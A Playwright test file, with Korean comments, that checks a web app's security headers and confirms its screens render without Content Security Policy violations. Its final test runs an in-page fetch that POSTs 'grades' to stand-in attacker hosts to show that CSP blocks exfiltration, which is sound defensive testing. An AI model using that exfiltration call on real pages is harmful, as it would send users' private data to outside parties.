// 보안 헤더(docs/decisions.md 32): 배포 빌드(next start)의 응답에 헤더가 붙는지, 주요 화면이 CSP 위반 없이 그려지는지 본다.
import { test, expect } from '@playwright/test';
import { prepare, ready } from './helpers';

test.beforeEach(async ({ page }) => prepare(page));

test('화면·정적 파일 응답에 보안 헤더가 붙는다', async ({ request }) => {
  for (const path of ['/', '/status', '/sw.js']) {
    const res = await request.get(path);
    expect(res.ok(), path).toBe(true);
    const h = res.headers();
    expect(h['content-security-policy'], path).toContain("frame-ancestors 'none'");
    expect(h['content-security-policy'], path).toContain("object-src 'none'");
    expect(h['x-frame-options'], path).toBe('DENY');
    expect(h['x-content-type-options'], path).toBe('nosniff');
    expect(h['referrer-policy'], path).toBe('strict-origin-when-cross-origin');
    expect(h['x-powered-by'], path).toBeUndefined();
  }
});

// QR(data: 이미지), 서비스 워커, 끌어서 옮기기처럼 CSP에 걸릴 수 있는 것이 있는 화면
const SCREENS = ['/#kim', '/#kim/roadmap', '/#kim/status', '/#kim/consult-card', '/#kim/compare', '/#song/status'];

for (const path of SCREENS) {
  test(`CSP 위반 없이 그려진다 ${path}`, async ({ page }) => {
    const blocked: string[] = [];
    page.on('console', (m) => {
      if (/Content Security Policy|Refused to (load|execute|connect|apply|frame)/i.test(m.text())) blocked.push(m.text());
    });
    await page.goto(path);
    await ready(page);
    await page.waitForTimeout(400);
    expect(blocked, blocked.join('\n')).toEqual([]);
  });
}

// 화면에 스크립트가 끼어들어도 브라우저에 저장된 성적을 바깥으로 보내지 못해야 한다. 응답은 시험이 흉내 내므로 실제로 나가지 않는다.
// *.supabase.co는 누구나 프로젝트를 만들 수 있어 따로 본다. 주소창을 옮기는 방식(location)은 CSP로 막지 못한다(docs/security-report.md 알려진 한계).
test('화면 안의 스크립트가 바깥 주소로 전송하지 못한다', async ({ page }) => {
  await page.route(/attacker\.(supabase\.co|example\.com)/, (route) => route.fulfill({ status: 200, headers: { 'access-control-allow-origin': '*' }, body: 'ok' }));
  await page.goto('/#kim');
  await ready(page);
  for (const url of ['https://attacker.supabase.co/rest/v1/x', 'https://attacker.example.com/x']) {
    const result = await page.evaluate((u) => fetch(u, { method: 'POST', body: 'grades' }).then(() => '보내짐', () => '막힘'), url);
    expect(result, url).toBe('막힘');
  }
});
